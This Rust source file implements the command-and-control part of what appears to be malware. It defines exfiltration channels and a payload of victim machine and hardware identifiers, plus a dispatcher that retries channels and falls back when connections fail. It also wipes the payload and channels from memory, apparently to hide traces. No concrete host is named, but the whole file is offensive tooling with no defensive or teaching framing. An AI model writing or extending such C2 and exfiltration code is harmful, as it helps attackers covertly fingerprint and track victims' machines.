use std::path::PathBuf;
use zeroize::Zeroize;

#[derive(Clone, Copy, PartialEq, Eq, Hash)]
pub enum ChannelError {
    Connection,
    Timeout,
    RateLimited,
    InvalidConfig,
    Other,
}

pub trait Channel: Send + Sync {
    fn name(&self) -> &'static str;
    fn send(&self, payload: &ExfilPayload) -> Result<(), ChannelError>;
    fn validate(&self) -> Result<(), ChannelError>;
    fn destroy(&mut self) {}
}
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ExfilPayload {
    pub machine_identifier: String,
    pub machine_hardware_id: String,
    pub nonce_hex: String,   // NEW
}

impl ExfilPayload {
    pub fn destroy(&mut self) {
        self.machine_identifier.zeroize();
        self.machine_hardware_id.zeroize();
        self.nonce_hex.zeroize();
    }
}

impl Drop for ExfilPayload {
    fn drop(&mut self) {
        self.destroy();
    }
}

pub struct C2 {
    channels: Vec<Box<dyn Channel>>,
    fallback: Option<Box<dyn Channel>>,
}

impl C2 {
    pub fn new() -> Self {
        C2 { channels: Vec::new(), fallback: None }
    }

    pub fn with(mut self, channel: Box<dyn Channel>) -> Self {
        self.channels.push(channel);
        self
    }

    pub fn fallback(mut self, channel: Box<dyn Channel>) -> Self {
        self.fallback = Some(channel);
        self
    }

    pub fn send(&self, payload: &ExfilPayload) -> Option<()> {
        let mut connection_failures: u8 = 0;

        for ch in &self.channels {
            if ch.validate().is_err() {
                continue;
            }

            match ch.send(payload) {
                Ok(()) => return Some(()),
                Err(ChannelError::Connection) => {
                    connection_failures += 1;
                    if connection_failures >= 2 {
                        return self.run_fallback(payload);
                    }
                }
                Err(_) => {}
            }
        }

        self.run_fallback(payload)
    }

    fn run_fallback(&self, payload: &ExfilPayload) -> Option<()> {
        let fb = self.fallback.as_ref()?;
        if fb.validate().is_err() {
            return None;
        }
        fb.send(payload).ok()
    }

    pub fn destroy(&mut self) {
        for ch in &mut self.channels {
            ch.destroy();
        }
        if let Some(fb) = &mut self.fallback {
            fb.destroy();
        }
        self.channels.clear();
        self.fallback = None;
    }
}